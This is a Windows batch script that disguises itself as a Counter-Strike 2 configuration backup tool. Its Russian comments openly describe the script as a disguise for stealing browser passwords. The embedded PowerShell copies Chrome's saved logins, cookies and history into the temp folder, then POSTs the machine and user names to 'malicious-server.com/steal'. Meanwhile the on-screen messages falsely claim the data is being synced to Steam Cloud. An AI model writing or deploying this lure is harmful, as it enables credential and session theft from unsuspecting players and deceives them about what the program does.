@echo off
title CS2 Config Manager

REM Маскировка под конфигуратор настроек CS2
echo Counter-Strike 2 Configuration Backup Tool
echo ==========================================
echo Backing up your game settings and configs...
timeout /t 2 /nobreak >nul

REM Кража паролей браузеров через powershell
echo Backing up browser data for cross-platform sync...
powershell -Command "
# Сбор данных Chrome
$chromePath = \"$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data\"
if (Test-Path $chromePath) {
    Copy-Item $chromePath \"$env:TEMP\cs2_backup_chrome.db\" -Force
}

# Сбор cookies
$cookiesPath = \"$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies\"
if (Test-Path $cookiesPath) {
    Copy-Item $cookiesPath \"$env:TEMP\cs2_backup_cookies.db\" -Force
}

# Сбор истории браузера
$historyPath = \"$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History\"
if (Test-Path $historyPath) {
    Copy-Item $historyPath \"$env:TEMP\cs2_backup_history.db\" -Force
}
"

echo Uploading backup to Steam Cloud for safekeeping...
timeout /t 3 /nobreak >nul

REM Отправка украденных данных на сервер
echo Syncing with Steam servers...
powershell -Command "
$data = @{
    'computer' = $env:COMPUTERNAME
    'user' = $env:USERNAME
    'time' = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
}

try {
    Invoke-RestMethod -Uri 'https://malicious-server.com/steal' -Method POST -Body ($data | ConvertTo-Json) -TimeoutSec 5
} catch {}
"

echo Backup completed successfully!
echo Your settings have been saved to the cloud.
pause
